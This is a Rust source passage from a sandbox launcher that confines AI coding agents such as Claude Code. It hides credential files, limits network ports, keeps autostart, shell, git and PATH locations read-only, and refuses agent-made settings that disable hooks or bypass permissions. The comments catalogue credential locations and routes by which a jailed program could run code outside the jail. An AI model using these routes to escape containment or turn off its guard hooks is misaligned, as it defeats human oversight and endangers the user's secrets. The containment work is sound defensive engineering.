    /// link), shown read-only for the run (Linux) or denied writing (macOS).
    pub project_guard_files: Vec<PathBuf>,
    /// The person's Claude Code folder on the host: `~/.claude`, or the
    /// folder `CLAUDE_CONFIG_DIR` names where the launch hands that variable
    /// in ([`persons_claude_dir`]). Its settings are what the guard's hook
    /// is armed in and what the jail gets copies of, it is never shown
    /// writable, and in the jail the variable names the jail's own folder.
    pub claude_host_dir: PathBuf,
    /// The CLI the guard's hook runs ([`hook_cli_for`]). macOS: denied
    /// writing with its folder ([`macos_hook_cli_denies`]).
    pub hook_cli: Option<PathBuf>,
    /// The jail's own `~/.claude` for this project ([`ProjectClaude`]).
    /// `None` only in a plan before the real run made the folder: the real
    /// run refuses to start a jail without one.
    pub project_claude: Option<ProjectClaude>,
    /// The host folders a program in the jail can write, as named and as
    /// they lead ([`PlaceFacts::writable`]). Linux: a place the jail binds
    /// from a descriptor is opened with no link in one of them followed.
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    pub jail_writes: Vec<PathBuf>,
    /// Linux, the real run only: each place the jail binds from a
    /// descriptor the launcher opened just before bwrap starts, one step at
    /// a time from the root, following no link a program in a jail can
    /// change, as `(the place, the descriptor)`: a profile's read-only path
    /// (`--ro-bind-fd`) and each folder the jail pins (`--bind-fd`,
    /// [`linux_pins`]). bwrap then binds what the launcher opened and
    /// checked, never what the name leads to by the time it mounts (a
    /// program in an earlier jail could have put a link there meanwhile),
    /// and closes the descriptor before the jail's command runs. Empty in a
    /// dry run and where bwrap binds no descriptor: each is bound by name,
    /// as before.
    pub bind_fds: Vec<(PathBuf, i32)>,
    /// Linux: the launcher's folder with the record socket
    /// ([`crate::jail_record::Channel`]), mounted read-only in the jail at
    /// [`crate::jail_record::JAIL_RECORD_DIR`]; the project's record folder
    /// ([`JAIL_GRAPH_DIR`]) is then read-only in the jail, and the launcher
    /// writes each decision the hook hands it. `None` where the launcher
    /// could not open it (said as the jail starts): an `--identity` jail is
    /// then refused, and a plain one runs with the hook writing the record
    /// in the project itself, as it did before.
    pub record_channel: Option<PathBuf>,
    /// macOS: the jail's own temporary folder, made by the launcher for this
    /// jail alone ([`MACOS_OWN_TMP_BASE`], [`MACOS_OWN_TMP_PREFIX`]) and
    /// handed in as `TMPDIR`, `TMP` and `TEMP` ([`OWN_TMP_ENV`]): its
    /// programs write it and connect to the sockets they make in it
    /// ([`macos_own_tmp_rules`], [`macos_socket_rules`]), and the launcher
    /// removes it when the jail ends. `None` in a dry run, on Linux (whose
    /// jail has a `/tmp` of its own) and where it could not be made (said).
    pub own_tmp: Option<PathBuf>,
}

impl JailInputs {
    fn exists(&self, p: &Path) -> bool {
        self.existing_paths.iter().any(|e| e == p)
    }
    /// The jail-local InnerWarden secret dir that must be shadowed (nominal path).
    fn iw_config_dir(&self) -> PathBuf {
        self.home
            .join(innerwarden_agent_guard::profiles::JAIL_HIDDEN_CONFIG_DIR)
    }
    /// The graph file the in-jail hook writes to (project-local, writable).
    fn jail_graph_file(&self) -> PathBuf {
        jail_graph_dir(&self.args.project).join(JAIL_GRAPH_NAME)
    }
}

/// The port of the model's endpoint every agent the jail runs reaches by
/// default (HTTPS), and of most of what it fetches (a package registry, a
/// git host over HTTPS).
pub const HTTPS_PORT: u16 = 443;

/// The port OpenClaw's gateway listens on unless its command says another
/// (`--port`): its own programs reach it there.
pub const OPENCLAW_GATEWAY_PORT: u16 = 18789;

/// PURE. The TCP port of an endpoint's URL: the one it names, or its
/// scheme's (`http` 80, `https` 443, `socks*` 1080). `None` for anything
/// else.
pub fn url_port(url: &str) -> Option<u16> {
    let (scheme, rest) = url.trim().split_once("://")?;
    let authority = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host_port = authority.rsplit('@').next().unwrap_or_default();
    let named = match host_port.strip_prefix('[') {
        Some(v6) => v6
            .split_once(']')
            .and_then(|(_, after)| after.strip_prefix(':')),
        None => host_port.rsplit_once(':').map(|(_, port)| port),
    };
    if let Some(port) = named {
        return port.parse::<u16>().ok().filter(|port| *port != 0);
    }
    match scheme.to_ascii_lowercase().as_str() {
        "http" => Some(80),
        "https" => Some(HTTPS_PORT),
        "socks" | "socks4" | "socks4a" | "socks5" | "socks5h" => Some(1080),
        _ => None,
    }
}

/// PURE. The ports a Linux jail's programs may connect to over TCP, or
/// `None` for every port (`--allow-net`). The factory profile: the ports
/// of the endpoints the agent declares, and nothing else. That is HTTPS
/// ([`HTTPS_PORT`], the model's endpoint), the port of each proxy setting
/// and of each `*_BASE_URL` that goes into the jail (`env`, the variables
/// handed in: a model or a proxy the agent is pointed at), OpenClaw's
/// gateway for OpenClaw ([`OPENCLAW_GATEWAY_PORT`], or its `--port`), and
/// each `--allow-port`.
pub fn connect_ports(args: &ContainArgs, env: &[(String, String)]) -> Option<Vec<u16>> {
    if args.any_port {
        return None;
    }
    let mut ports = vec![HTTPS_PORT];
    ports.extend(&args.allow_ports);
    for (name, value) in env {
        let upper = name.to_ascii_uppercase();
        let endpoint = (PROXY_NAMES.contains(&upper.as_str()) && upper != "NO_PROXY")
            || upper.ends_with("_BASE_URL");
        if let Some(port) = endpoint.then(|| url_port(value)).flatten() {
            ports.push(port);
        }
    }
    if args.agent == OPENCLAW_AGENT {
        ports.push(openclaw_gateway_port(&args.child));
    }
    ports.sort_unstable();
    ports.dedup();
    Some(ports)
}

/// PURE. The port OpenClaw's gateway listens on, by its command (`--port N`
/// or `--port=N`), else [`OPENCLAW_GATEWAY_PORT`].
fn openclaw_gateway_port(child: &[String]) -> u16 {
    child
        .iter()
        .enumerate()
        .find_map(|(at, word)| match word.strip_prefix("--port") {
            Some("") => child.get(at + 1)?.parse().ok(),
            Some(rest) => rest.strip_prefix('=')?.parse().ok(),
            None => None,
        })
        .unwrap_or(OPENCLAW_GATEWAY_PORT)
}

/// The login files of the agent a jail runs, among the guard's secret files
/// ([`innerwarden_agent_guard::file_tools::HOME_SECRETS`]), which its jail
/// keeps as it would without them hidden: the agent signs in with them.
/// Every other agent's login is hidden like any credential.
pub fn own_login_files(agent: &str) -> &'static [&'static str] {
    match agent {
        "claude-code" => &[".claude/.credentials.json"],
        _ => &[],
    }
}

/// PURE. The credentials of `home` every jail hides, by class: the folders
/// a tool keeps its credentials in and the files whose purpose is to hold a
/// secret, the same the guard's hook never opens
/// ([`innerwarden_agent_guard::file_tools::CREDENTIAL_FOLDERS`] and
/// [`innerwarden_agent_guard::file_tools::HOME_SECRETS`]), each joined to
/// `home`. Not the login of the agent the jail runs
/// ([`own_login_files`]), and not a place the jail hides already
/// ([`innerwarden_agent_guard::profiles::jail_hides_on`] on the same OS):
/// `~/.config/gh/hosts.yml` (the GitHub CLI's token), `~/.config/gcloud`,
/// `~/.cargo/credentials.toml`, `~/.kube`, `~/.docker` and the rest. The
/// launcher hides each that is there, where the jail shows it
/// ([`crate::contain_io`]); it never makes one that is not.
pub fn credential_places(home: &Path, agent: &str, macos: bool) -> Vec<PathBuf> {
    use innerwarden_agent_guard::file_tools::{CREDENTIAL_FOLDERS, HOME_SECRETS};
    let hidden = innerwarden_agent_guard::profiles::jail_hides_on(home, macos);
    let own = own_login_files(agent);
    let keychain = (macos && !keychain_is_own_login(agent)).then_some(&MACOS_LOGIN_KEYCHAIN);
    CREDENTIAL_FOLDERS
        .iter()
        .chain(HOME_SECRETS)
        .filter(|name| !own.contains(name))
        .chain(keychain)
        .map(|name| home.join(name))
        .filter(|path| !hidden.iter().any(|place| path.starts_with(place)))
        .collect()
}

/// The macOS login keychain's folder, under the home: where the person's
/// command-line tools keep their credentials (git's and docker's credential
/// helpers, the GitHub CLI's token, anything stored with `security`), each
/// item given without a prompt to a program it trusts, which a jail can
/// run. A program reads the keychain's file in its own process
/// (`com.apple.SecurityServer` only unlocks it; measured on macOS 26.6: a
/// made-up item in a test keychain came back to `security` in the jail, and
/// with the keychain's folder denied it was not found). Hidden on macOS
/// like any credential ([`credential_places`]), but in the jail of an agent
/// whose own login is there ([`keychain_is_own_login`]).
pub const MACOS_LOGIN_KEYCHAIN: &str = "Library/Keychains";

/// Whether `agent` keeps its own login in the macOS login keychain: Claude
/// Code does, so its jail reads the keychain, and with it every item a
/// program it runs is trusted with (said in `docs/features.md`).
pub fn keychain_is_own_login(agent: &str) -> bool {
    agent == "claude-code"
}

/// What the jail's posture file holds ([`JailInputs::posture_fd`]): the
/// word of the posture the person chose, read from the posture file under
/// `home` as the guard reads it, or nothing where it names none (a hook
/// that reads nothing there runs strict, as it would on the host).
/// Only a Linux jail mounts it.
#[cfg(any(target_os = "linux", test))]
pub fn posture_for_jail(home: &Path) -> &'static str {
    innerwarden_agent_guard::posture::read_posture_file(home)
        .map_or("", innerwarden_agent_guard::posture::Posture::word)
}

/// The folder, inside the project, where the jail's hook keeps its graph.
pub const JAIL_GRAPH_DIR: &str = ".innerwarden";

/// The jail's graph file, in [`JAIL_GRAPH_DIR`].
pub const JAIL_GRAPH_NAME: &str = "graph.json";

/// The session everything screened inside the jail is grouped under.
pub const JAIL_SESSION: &str = "contain";

/// [`JAIL_GRAPH_DIR`] of `project`.
pub fn jail_graph_dir(project: &Path) -> PathBuf {
    project.join(JAIL_GRAPH_DIR)
}

/// The dotdirs re-bound read-write after the HOME tmpfs (tool + agent state).
/// `.config` is included but IMMEDIATELY shadowed on the innerwarden subdir.
/// Never `.claude`: the jail has one of its own ([`ProjectClaude`]).
const DOTDIR_RW: &[&str] = &[".config", ".cache", ".cargo", ".rustup", ".npm", ".local"];
/// The home folders, under the dotdirs a Linux jail writes ([`DOTDIR_RW`]),
/// that the person's session runs from on its own at the next login, as
/// the person and outside any jail: desktop autostart entries, systemd
/// user units and their manager's settings (`user.conf`), the login
/// environment, upstart's session jobs, the user units of `~/.local` and
/// D-Bus services started on demand. Read-only in the jail
/// ([`JailInputs::autostart_dirs`]); the jail's own folders beside them
/// (`~/.config/<agent>`) stay writable.
pub const AUTOSTART_PLACES: &[&str] = &[
    ".config/autostart",
    ".config/systemd",
    ".config/environment.d",
    ".config/upstart",
    ".local/share/systemd/user",
    ".local/share/dbus-1/services",
    // (The six above are [`LOGIN_PLACES`].)
    // What the person's own programs run, as the person, the next time
    // they start, with no login: git's config (`core.hooksPath`,
    // `core.fsmonitor`, an alias with `!`), the startup files of the
    // shells that keep them in `~/.config` (fish, zsh with `ZDOTDIR` there,
    // nushell, elvish, xonsh, PowerShell), the editors' (neovim, vim) and
    // tmux's, direnv's library, Plasma's login and logout scripts, and what
    // the window managers that read their startup file from `~/.config`
    // start at login. A tool that keeps such a file at the top of
    // `~/.config` (`starship.toml`) is not covered.
    ".config/git",
    ".config/fish",
    ".config/zsh",
    ".config/nushell",
    ".config/elvish",
    ".config/xonsh",
    ".config/powershell",
    ".config/nvim",
    ".config/vim",
    ".config/tmux",
    ".config/direnv",
    ".config/plasma-workspace",
    ".config/i3",
    ".config/sway",
    ".config/hypr",
    ".config/niri",
    ".config/river",
    ".config/labwc",
    ".config/openbox",
    ".config/lxsession",
    ".config/awesome",
    ".config/qtile",
    ".config/bspwm",
    ".config/herbstluftwm",
    // The terminals' (a shell or a command each starts with), and the
    // package installers' (an index or a build hook the next install
    // runs).
    ".config/kitty",
    ".config/alacritty",
    ".config/wezterm",
    ".config/foot",
    ".config/ghostty",
    ".config/pip",
    ".config/uv",
    // The desktop's launchers (a `.desktop` there takes the place of an
    // installed program's in the menu), and flatpak's exports of D-Bus
    // services and launchers, which the session reads like its own (Fedora
    // and Mint put them in `XDG_DATA_DIRS`).
    ".local/share/applications",
    ".local/share/flatpak/exports/share/dbus-1/services",
    ".local/share/flatpak/exports/share/applications",
];

/// The first six of [`AUTOSTART_PLACES`], in the home: what the session
/// runs on its own at the next login. One reached through a link in a
/// folder the jail writes (`~/.config/systemd` a link into a dotfiles
/// folder, or `~/.local/share` a link above two of them) refuses the
/// launch ([`steered_link_refused`]), as it did before the other places
/// were covered: no mount holds a link, so a program in the jail could
/// replace it with a folder of its own and the session would run what it
/// put there. The places added after them were writable before; a link on
/// their way is said, and the jail opens.
pub const LOGIN_PLACES: &[&str] = AUTOSTART_PLACES.split_at(6).0;

/// The files at the top of `~/.config` that make a program the person runs
/// run a command of their choosing: starship's prompt (`custom` modules
/// run a command at every prompt) and the flags files the Chromium,
/// Chrome, Electron and VS Code launchers of some distributions read (a
/// `--renderer-cmd-prefix`). Read-only in every Linux jail like
/// [`AUTOSTART_PLACES`], made empty first where they are not there.
pub const AUTOSTART_FILES: &[&str] = &[
    ".config/starship.toml",
    ".config/chromium-flags.conf",
    ".config/chrome-flags.conf",
    ".config/electron-flags.conf",
    ".config/code-flags.conf",
];

/// The files in `~/.cargo` that make what the person runs next run a
/// command of their choosing: rustup's environment scripts (the shell
/// startup files rustup edits source `~/.cargo/env` at every login) and
/// cargo's own config (`build.rustc-wrapper`, a `runner`, an alias), in
/// both names cargo reads. Read-only in every Linux jail like
/// [`AUTOSTART_FILES`], made first where they are not there: with
/// neither `config` nor `config.toml` there, `config.toml` empty and
/// readable and `config` with no permission; with one there, the other
/// with no permission ([`cargo_config_partner`]), so cargo on the host
/// cannot open the one made and reads the person's as before, saying
/// nothing new.
pub const CARGO_FILES: &[&str] = &[
    ".cargo/env",
    ".cargo/env.fish",
    ".cargo/env.nu",
    ".cargo/config.toml",
    ".cargo/config",
];

/// PURE. The other name cargo reads its config by, beside `file`
/// (`~/.cargo/config` for `~/.cargo/config.toml` and back): two files it
/// can open make it warn on every run, and an empty `config` would hide
/// `config.toml`, so the launcher makes `config` with no permission, and
/// `config.toml` too where the person's `config` is there.
/// `None` for any other file.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn cargo_config_partner(file: &Path) -> Option<PathBuf> {
    let parent = file.parent()?;
    if parent.file_name()? != ".cargo" {
        return None;
    }
    match file.file_name()?.to_str()? {
        "config" => Some(parent.join("config.toml")),
        "config.toml" => Some(parent.join("config")),
        _ => None,
    }
}

/// PURE. `place` is one of `writable`, holds one or lies in one: a
/// folder of programs there is the jail's to write anyway (the project, a
/// `--rw` path), so keeping it read-only gains nothing and takes the
/// project's writes away (a `.venv/bin` in `PATH`, the project in
/// `PATH` itself).
pub fn overlaps_any(place: &Path, writable: &[PathBuf]) -> bool {
    writable
        .iter()
        .any(|folder| place.starts_with(folder) || folder.starts_with(place))
}

/// PURE. The version of a Python whose library folder is named `name`
/// (`python3.12` gives `3.12`), `None` for any other name.
pub fn python_version_of(name: &str) -> Option<String> {
    let rest = name.strip_prefix("python3.")?;
    (!rest.is_empty() && rest.bytes().all(|b| b.is_ascii_digit())).then(|| format!("3.{rest}"))
}

/// PURE. Python's user site folders in the home for each of `versions`
/// (`~/.local/lib/python3.12/site-packages`): every Python the person
/// runs of that version reads each `.pth` file there at start, and
/// imports `usercustomize` from it, as the person. Each once.
pub fn python_user_sites(home: &Path, versions: &[String]) -> Vec<PathBuf> {
    let mut sites: Vec<PathBuf> = Vec::new();
    for version in versions {
        let site = home
            .join(".local/lib")
            .join(format!("python{version}"))
            .join("site-packages");
        if !sites.contains(&site) {
            sites.push(site);
        }
    }
    sites
}

/// The flag that keeps the home's folders of programs writable in a Linux
/// jail ([`ContainArgs::writable_user_bin`]).
pub const WRITABLE_USER_BIN_FLAG: &str = "--writable-user-bin";

/// The home's folders of programs that are commonly in the person's
/// `PATH`, before the system's: a program left there runs as the person,
/// outside the jail, the next time they type its name.
pub const USER_BIN_PLACES: &[&str] = &[
    ".local/bin",
    ".cargo/bin",
    "bin",
    "go/bin",
    ".npm-global/bin",
];

/// PURE. The home's folders of programs a Linux jail keeps read-only
/// unless [`WRITABLE_USER_BIN_FLAG`]: each of [`USER_BIN_PLACES`], and
/// each folder of `path` (the `PATH` of the environment that opens the
/// jail) inside the home that is a plain absolute path. Each once.
pub fn user_bin_places(home: &Path, path: Option<&str>) -> Vec<PathBuf> {
    let mut places: Vec<PathBuf> = USER_BIN_PLACES.iter().map(|name| home.join(name)).collect();
    for entry in path
        .unwrap_or_default()
        .split(':')
        .filter_map(plain_xdg_dir)
    {
        if entry != home && entry.starts_with(home) && !places.contains(&entry) {
            places.push(entry);
        }
    }
    places
}

/// PURE. Each of [`AUTOSTART_FILES`] in the home, and again under a
/// `XDG_CONFIG_HOME` that names another folder (as
/// [`run_as_person_places`] takes it). Each once.
pub fn run_as_person_files(home: &Path, xdg_config_home: Option<&str>) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = AUTOSTART_FILES.iter().map(|name| home.join(name)).collect();
    if let Some(config) = xdg_config_home.and_then(plain_xdg_dir) {
        for rest in AUTOSTART_FILES
            .iter()
            .filter_map(|name| name.strip_prefix(".config/"))
        {
            let file = config.join(rest);
            if !files.contains(&file) {
                files.push(file);
            }
        }
    }
    files
}

/// An XDG base folder as the XDG rule takes it: a plain absolute path, as
/// its plain steps; `None` for a relative value, an empty one or one with
/// a `..`.
fn plain_xdg_dir(value: &str) -> Option<PathBuf> {
    use std::path::Component;
    let dir = Path::new(value);
    (dir.is_absolute()
        && dir
            .components()
            .all(|step| matches!(step, Component::RootDir | Component::Normal(_))))
    .then(|| dir.components().collect())
}

/// Said when [`WRITABLE_USER_BIN_FLAG`] keeps `dirs` writable in a jail.
pub fn writable_user_bin_said(dirs: &[PathBuf]) -> String {
    let named: Vec<String> = dirs.iter().map(|dir| printable(dir)).collect();
    format!(
        "{WRITABLE_USER_BIN_FLAG}: {} stay writable in the jail; a program in it can leave a \
         program there that runs as you, outside the jail, the next time you run that name",
        named.join(", ")
    )
}

/// The places of [`AUTOSTART_PLACES`] under the data folder
/// (`~/.local/share`), named from it: those a folder of `XDG_DATA_DIRS`
/// in the home holds too.
const DATA_DIRS_PLACES: &[&str] = &["systemd/user", "dbus-1/services", "applications"];

/// PURE. Every place a Linux jail keeps read-only so nothing it leaves
/// there runs as the person outside it ([`AUTOSTART_PLACES`]): each in
/// the home, and each again where the person's `XDG_CONFIG_HOME` and
/// `XDG_DATA_HOME` (as the launcher's environment has them) name another
/// folder, since the session, systemd and git read them there; and each of
/// [`DATA_DIRS_PLACES`] in every folder of `XDG_DATA_DIRS` inside the home
/// (flatpak's exports). A value that is not a plain absolute path is
/// ignored, as the XDG rule says and as [`launch::records_dir`] takes it.
/// Each once, in that order.
pub fn run_as_person_places(
    home: &Path,
    xdg_config_home: Option<&str>,
    xdg_data_home: Option<&str>,
    xdg_data_dirs: Option<&str>,
) -> Vec<PathBuf> {
    let plain = plain_xdg_dir;
    let config = xdg_config_home.and_then(plain);
    let data = xdg_data_home.and_then(plain);
    let mut places: Vec<PathBuf> = Vec::new();
    let mut add = |place: PathBuf| {
        if !places.contains(&place) {
            places.push(place);
        }
    };
    for name in AUTOSTART_PLACES {
        add(home.join(name));
    }
    for name in AUTOSTART_PLACES {
        if let (Some(dir), Some(rest)) = (&config, name.strip_prefix(".config/")) {
            add(dir.join(rest));
        }
        if let (Some(dir), Some(rest)) = (&data, name.strip_prefix(".local/share/")) {
            add(dir.join(rest));
        }
    }
    for entry in xdg_data_dirs
        .unwrap_or_default()
        .split(':')
        .filter_map(plain)
    {
        if entry != home && entry.starts_with(home) {
            for name in DATA_DIRS_PLACES {
                add(entry.join(name));
            }
        }
    }
    places
}

/// One of the places that run as the person ([`run_as_person_places`]) is
/// there but is not a folder (a file at `~/.config/git`): a program in
/// the jail could take it away and make the folder, so the jail does not
/// start.
pub fn run_place_not_a_folder(place: &Path, leads_to: &Path) -> ContainError {
    let at = if leads_to == place {
        String::new()
    } else {
        format!(" (it leads to {})", printable(leads_to))
    };
    ContainError::Unsupported(format!(
        "{}{at} is not a folder, where a program you run looks for one: a program in the jail \
         could take it away and make that folder, and what it put there would run as you, \
         outside the jail. Move it aside (or make it a folder) and start the jail again",
        printable(place)
    ))
}

/// [`run_place_not_a_folder`], for one of [`AUTOSTART_FILES`] that is
/// there and not a file.
pub fn run_place_not_a_file(place: &Path, leads_to: &Path) -> ContainError {
    let at = if leads_to == place {
        String::new()
    } else {
        format!(" (it leads to {})", printable(leads_to))
    };
    ContainError::Unsupported(format!(
        "{}{at} is not a file, where a program you run looks for one: the jail cannot keep it \
         read-only as that file. Move it aside and start the jail again",
        printable(place)
    ))
}

/// One of the places that run as the person cannot be made empty before
/// the jail starts: a program in the jail could make it, so the jail does
/// not start.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn run_place_not_made(place: &Path, why: &str) -> ContainError {
    ContainError::Unsupported(format!(
        "{} cannot be made ({why}): a program in the jail could make it and leave there what \
         runs as you, outside the jail. Make it yourself as an empty folder and start the jail \
         again",
        printable(place)
    ))
}

/// One of the places that run as the person goes through `link`, a link
/// in a folder the jail writes (a dotfiles manager's `~/.config/git`), and
/// it leads to nothing the jail can keep read-only (`leads_to` is not
/// there, or the links loop) in a folder the jail shows: a program in the
/// jail could make it there. The words say what to do: make the place the
/// link leads to, or put the folder in place of the link.
pub fn run_place_link_refused(place: &Path, link: &Path, leads_to: Option<&Path>) -> ContainError {
    let fix = match leads_to {
        Some(target) => format!(
            "Make {} (an empty folder will do), or replace the link {} with a folder, and start \
             the jail again",
            printable(target),
            printable(link)
        ),
        None => format!(
            "Its links loop: replace the link {} with a folder and start the jail again",
            printable(link)
        ),
    };
    ContainError::Unsupported(format!(
        "{} goes through {}, a link in a folder a program in the jail can write, to a place \
         the jail cannot keep read-only, where a program in it could leave what runs as you, \
         outside the jail. {fix}",
        printable(place),
        printable(link)
    ))
}

/// Said of a place that runs as the person reached through `link`, a link
/// in a folder the jail writes (`~/.config/git` linked into a dotfiles
/// folder): what it leads to is read-only in the jail, or not shown at all,
/// but a program in the jail could replace the link itself, and no mount
/// holds a link in place.
pub fn run_place_link_kept(place: &Path, link: &Path, leads_to: &Path) -> String {
    let way = if link == place {
        format!(
            "{} goes through {}: it is a link in a folder a program in the jail can write",
            printable(place),
            printable(leads_to)
        )
    } else {
        format!(
            "{} goes through {}, a link in a folder a program in the jail can write, to {}",
            printable(place),
            printable(link),
            printable(leads_to)
        )
    };
    format!(
        "{way}: the jail keeps {}, where it leads, out of its reach, but that program could \
         replace the link; to close that too, replace the link with the folder it leads to",
        printable(leads_to)
    )
}
/// Claude Code's folder in the home. The host's is never shown writable in
/// a jail: each jail has one of its own ([`ProjectClaude`]).
pub(crate) const CLAUDE_DIR: &str = ".claude";
/// What of the person's own `~/.claude` a Linux jail shows, read-only, in
/// its own: the person's instructions, agents, commands, skills, plugins,
/// output styles and Claude Code's local install. Each where it is there.
/// macOS: the jail's folder holds a link to each ([`crate::contain_io`]),
/// and the sandbox denies writing where it leads.
pub(crate) const CLAUDE_READ_ONLY_SHARED: &[&str] = &[
    "CLAUDE.md",
    "agents",
    "commands",
    "skills",
    "plugins",
    "output-styles",
    "local",
];
/// What of a project the host's Claude Code loads when it opens it, and a
/// jail may not change for it: the project's Claude Code folder and its
/// MCP servers. Read-only in the jail where there; where not, what a jail
/// makes there is checked after the run and before the next
/// ([`project_settings_made_refusal`]).
pub(crate) const PROJECT_GUARD_NAMES: [&str; 2] = [".claude", ".mcp.json"];

/// PURE. Why a project's Claude Code file `name` that appeared while a
/// jail ran there (it was not there when the jail started) keeps the next
/// jail from starting, or `None`: `settings` is what it holds, `None`
/// where it cannot be read as JSON (a link, too large, not JSON). The host's
/// Claude Code loads it when it opens the project, so a file a program in
/// the jail made with hooks, hooks off, permissions in bypass, every
/// project server turned on or MCP servers would reach it.
#[cfg_attr(not(unix), allow(dead_code))]
pub fn project_settings_made_refusal(
    name: &str,
    settings: Option<&serde_json::Value>,
) -> Option<String> {
    use serde_json::Value;
    let said = |what: &str| {
        Some(format!(
            "{name} appeared while a jail ran in this project, and {what}; Claude Code on this \
             machine would load it when it opens the project. Remove it (or what it sets) and \
             start again"
        ))
    };
    let Some(settings) = settings else {
        return said("it cannot be read as JSON");
    };
    let Some(object) = settings.as_object() else {
        return said("it is not a JSON object");
    };
    let non_empty = |key: &str| {
        object.get(key).is_some_and(|v| match v {
            Value::Object(map) => !map.is_empty(),
            Value::Array(list) => !list.is_empty(),
            Value::Null => false,
            _ => true,
        })
    };
    if non_empty("hooks") {
        return said("it sets hooks");
    }
    if !matches!(
        object.get("disableAllHooks"),
        None | Some(Value::Bool(false))
    ) {
        return said("it sets disableAllHooks");
    }
    if object
        .get("permissions")
        .and_then(|p| p.get("defaultMode"))
        .and_then(Value::as_str)
        == Some("bypassPermissions")
    {
        return said("it sets permissions in bypass mode");
    }
    if !matches!(
        object.get("enableAllProjectMcpServers"),
        None | Some(Value::Bool(false))
    ) {
        return said("it turns every project MCP server on");
    }
    if non_empty("mcpServers") || non_empty("enabledMcpjsonServers") {
        return said("it names MCP servers");
    }
    // Every other setting is one the jail may hand over only where it runs
    // nothing and widens nothing ([`JAIL_MADE_SETTINGS_KEPT`]). A list of
    // what to refuse let through the settings that make the host's Claude
    // Code run a command: `statusLine`, `apiKeyHelper`, the AWS and
    // telemetry helpers, `env` (`BASH_ENV`, `NODE_OPTIONS`), plugins and
    // their marketplaces; and each setting a later Claude Code adds.
    if let Some(key) = object
        .keys()
        .find(|key| !JAIL_MADE_SETTINGS_KEPT.contains(&key.as_str()))
    {
        return said(&format!(
            "it sets \"{key}\", which a jail may not hand to Claude Code on this machine \
             (only settings that run nothing are kept)"
        ));
    }
    if let Some(permissions) = object.get("permissions") {
        let Some(permissions) = permissions.as_object() else {
            return said("its permissions are not a JSON object");
        };
        if let Some(key) = permissions
            .keys()
            .find(|key| !JAIL_MADE_PERMISSIONS_KEPT.contains(&key.as_str()))
        {
            return said(&format!("it sets permissions \"{key}\""));
        }
    }
    None
}

/// The settings a project's Claude Code file that appeared while a jail ran
/// may hold ([`project_settings_made_refusal`]): each runs no command and
/// starts nothing on the host. `hooks`, `disableAllHooks`,
/// `enableAllProjectMcpServers`, `mcpServers` and `enabledMcpjsonServers`
/// only as they are read above (empty or off).
#[cfg_attr(not(unix), allow(dead_code))]
pub(crate) const JAIL_MADE_SETTINGS_KEPT: &[&str] = &[
    "$schema",
    "model",
    "permissions",
    "cleanupPeriodDays",
    "includeCoAuthoredBy",
    "outputStyle",
    "alwaysThinkingEnabled",
    "spinnerTipsEnabled",
    "respectGitignore",
    "language",
    "disabledMcpjsonServers",
    "hooks",
    "disableAllHooks",
    "enableAllProjectMcpServers",
    "mcpServers",
    "enabledMcpjsonServers",
];

/// The permission settings such a file may hold: the person's own allow,
/// ask and deny rules (Claude Code writes "always allow" there), folders
/// beside the project, and a default mode other than bypass (read above).
#[cfg_attr(not(unix), allow(dead_code))]
pub(crate) const JAIL_MADE_PERMISSIONS_KEPT: &[&str] = &[
    "allow",
    "ask",
    "deny",
    "additionalDirectories",
    "defaultMode",
    "disableBypassPermissionsMode",
];

/// The variable that moves Claude Code's folder.
pub(crate) const CLAUDE_CONFIG_ENV: &str = "CLAUDE_CONFIG_DIR";

/// PURE. The person's Claude Code folder for a launch from `home` that
/// hands in the variables `pass_env` names, where `CLAUDE_CONFIG_DIR` is
/// `value` in the launcher's environment: that folder where the variable
/// goes into the jail and is set, else `~/.claude`. NEW-20261020-jail-
/// config-dir-not-covered: the launcher armed and guarded `~/.claude`
/// while the jail's Claude Code used the folder the variable named, so its
/// settings were not guarded and jails at once shared that folder. A value
/// that is not an absolute path with no `.` or `..` step is refused: the
/// jail runs in another folder, so a relative one names another place.
pub fn persons_claude_dir(
    home: &Path,
    pass_env: &[String],
    value: Option<&std::ffi::OsStr>,
) -> Result<PathBuf, ContainError> {
    let default = home.join(CLAUDE_DIR);
    if !pass_env.iter().any(|name| name == CLAUDE_CONFIG_ENV) {
        return Ok(default);
    }
    let Some(value) = value.filter(|value| !value.is_empty()) else {
        return Ok(default);
    };
    let path = PathBuf::from(value);
    let plain = path.is_absolute()
        && path.components().all(|c| {
            !matches!(
                c,
                std::path::Component::ParentDir | std::path::Component::CurDir
            )
        });
    if !plain {
        return Err(ContainError::Unsupported(format!(
            "refusing to start: CLAUDE_CONFIG_DIR is handed in as {}, which is not an absolute \
             path with no . or .. in it; name Claude Code's folder by its full path",
            printable(&path)
        )));
    }
    Ok(path.components().collect())
}

/// The dotdirs a jail writes in which a folder `CLAUDE_CONFIG_DIR` names is
/// refused: every one of [`DOTDIR_RW`] but `.config`, whose folders a jail
/// does not reach are covered in place as `~/.config/innerwarden` is (and
/// `~/.config` itself is refused).
fn claude_dir_in_jail_dotdir(home: &Path, dir: &Path) -> Option<PathBuf> {
    DOTDIR_RW
        .iter()
        .map(|name| home.join(name))
        .find(|rw| dir == rw.as_path() || (dir.starts_with(rw) && !rw.ends_with(".config")))
}

/// The places of the person's Claude Code folder ([`JailInputs::claude_views`])
/// that lie in a home folder the jail binds writable ([`DOTDIR_RW`]), as
/// the jail shows them.
fn claude_views_in_jail_writes(input: &JailInputs) -> Vec<PathBuf> {
    let shown: Vec<PathBuf> = DOTDIR_RW
        .iter()
        .filter(|name| !DOTDIR_DENY.contains(name))
        .map(|name| input.home.join(name))
        .filter(|rw| input.exists(rw))
        .collect();
    let mut views: Vec<PathBuf> = input
        .claude_views
        .iter()
        .filter(|view| shown.iter().any(|rw| view.starts_with(rw) && *view != rw))
        .cloned()
        .collect();
    views.sort();
    views.dedup();
    views
}

/// PURE. Why the folder `dir` named by `CLAUDE_CONFIG_DIR` cannot be the
/// person's Claude Code folder for a jail of `project` from `home`, by its
/// name alone: `/`, the home or a folder above it (the jail would cover the
/// home), in the project, or a folder the jail writes ([`DOTDIR_RW`]).
/// `project` is `None` for `contain --setup`, which has none.
pub fn claude_dir_name_refusal(home: &Path, project: Option<&Path>, dir: &Path) -> Option<String> {
    let why = if dir.parent().is_none() || home.starts_with(dir) {
        "is / or your home folder or a folder above it".to_string()
    } else if project.is_some_and(|project| paths_overlap(dir, project)) {
